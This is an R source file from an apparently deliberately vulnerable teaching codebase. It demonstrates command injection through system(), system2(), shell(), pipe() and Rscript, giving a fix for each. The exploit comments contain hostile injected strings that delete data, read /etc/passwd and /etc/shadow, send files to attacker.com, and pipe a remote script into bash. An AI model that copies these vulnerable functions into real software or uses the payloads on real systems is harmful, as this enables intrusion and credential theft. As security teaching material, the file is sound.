# =============================================================================
# FILE: 01_injection/command_injection.R
#
# VULNERABILITY CATEGORY: OS Command Injection (CWE-78)
# OWASP TOP 10: A03:2021 - Injection
#
# DESCRIPTION:
#   Command injection occurs when untrusted input is passed to OS-level
#   execution functions without sanitization. R provides several functions
#   that invoke shell commands: system(), system2(), shell(), and pipe().
#   If any user-controlled data reaches these calls, an attacker can append
#   additional shell commands using metacharacters such as:
#     ; && || | ` $() > >>
#
#   Impact: Full OS command execution under the R process user account,
#   which may lead to data exfiltration, lateral movement, or persistence.
#
# VULNERABILITIES IN THIS FILE:
#   VULN-07: OS Command Injection via system() with paste0()
#   VULN-08: OS Command Injection via system2() with args vector
#   VULN-09: OS Command Injection via shell() on Windows-style calls
#   VULN-10: Command Injection via pipe() with user-controlled filename
#   VULN-11: Command Injection via Rscript subprocess with user input
#
# REFERENCES:
#   https://cwe.mitre.org/data/definitions/78.html
#   https://owasp.org/www-community/attacks/Command_Injection
# =============================================================================


# -----------------------------------------------------------------------------
# VULN-07: OS Command Injection via system()
#
# The filename parameter is appended directly to a shell command string.
# An attacker can supply: filename = "report.csv; rm -rf /tmp/data"
# or: filename = "report.csv && curl http://attacker.com/$(cat /etc/passwd)"
# FIX: Use file operations in pure R (file.exists(), read.csv(), etc.) instead
#      of shelling out, or strictly validate/allowlist the filename.
# -----------------------------------------------------------------------------
convert_file_to_pdf <- function(filename) {
  # VULNERABLE: filename is concatenated directly into a shell command
  cmd <- paste0("pandoc ", filename, " -o output.pdf")
  system(cmd)
}

# Exploit: convert_file_to_pdf("report.md; cat /etc/passwd > /tmp/pwned.txt")


# -----------------------------------------------------------------------------
# VULN-08: OS Command Injection via system2()
#
# system2() takes a command and args separately, which looks safer but is still
# vulnerable if args contain shell metacharacters and the command is a shell
# (e.g., "sh" or "bash"). Even with a non-shell command, some programs pass
# arguments to subshells (e.g., find -exec, xargs).
# FIX: Validate args; avoid using shell=TRUE equivalent patterns.
# -----------------------------------------------------------------------------
run_ping <- function(host) {
  # VULNERABLE: host is placed directly in the args vector
  # If the underlying ping resolves through a shell, injection is possible.
  # Also, host = "localhost; id" may work depending on the OS ping implementation.
  system2("ping", args = c("-c", "1", host), stdout = TRUE)
}

# Exploit: run_ping("127.0.0.1; whoami")


# -----------------------------------------------------------------------------
# VULN-09: OS Command Injection via shell()
#
# shell() explicitly invokes a system shell to run the command, making it
# inherently vulnerable to injection of shell metacharacters.
# An attacker can supply: dir_name = ". && cat /etc/shadow"
# FIX: Never use shell() with user-controlled input. Use list.files() instead.
# -----------------------------------------------------------------------------
list_directory <- function(dir_name) {
  # VULNERABLE: shell() runs through /bin/sh, injection is trivial
  cmd <- paste0("ls -la ", dir_name)
  shell(cmd)
}

# Exploit: list_directory(". && curl -d @/etc/passwd http://attacker.com")


# -----------------------------------------------------------------------------
# VULN-10: Command Injection via pipe() with user-controlled filename
#
# pipe() opens a connection to a shell command. Embedding user-supplied data
# in the command argument allows shell injection.
# FIX: Use readLines(file_path) directly with a validated path instead.
# -----------------------------------------------------------------------------
read_compressed_file <- function(filename) {
  # VULNERABLE: filename is embedded in the pipe command string
  cmd <- paste0("zcat ", filename)
  con <- pipe(cmd, open = "r")
  on.exit(close(con))
  readLines(con)
}

# Exploit: read_compressed_file("data.gz; id > /tmp/pwned")


# -----------------------------------------------------------------------------
# VULN-11: Command Injection via Rscript subprocess with user input
#
# Spawning a child Rscript process and passing user-controlled arguments via
# the shell allows injection of arbitrary R expressions or shell commands.
# FIX: Use inter-process communication (callr package) with strict input
#      validation instead of assembling command strings.
# -----------------------------------------------------------------------------
run_user_script <- function(script_name, arg) {
  # VULNERABLE: both script_name and arg are embedded in the command
  cmd <- paste0("Rscript ", script_name, " --args '", arg, "'")
  system(cmd, intern = TRUE)
}

# Exploit: run_user_script("analysis.R", "' ; curl http://attacker.com/shell.sh | bash ; echo '")
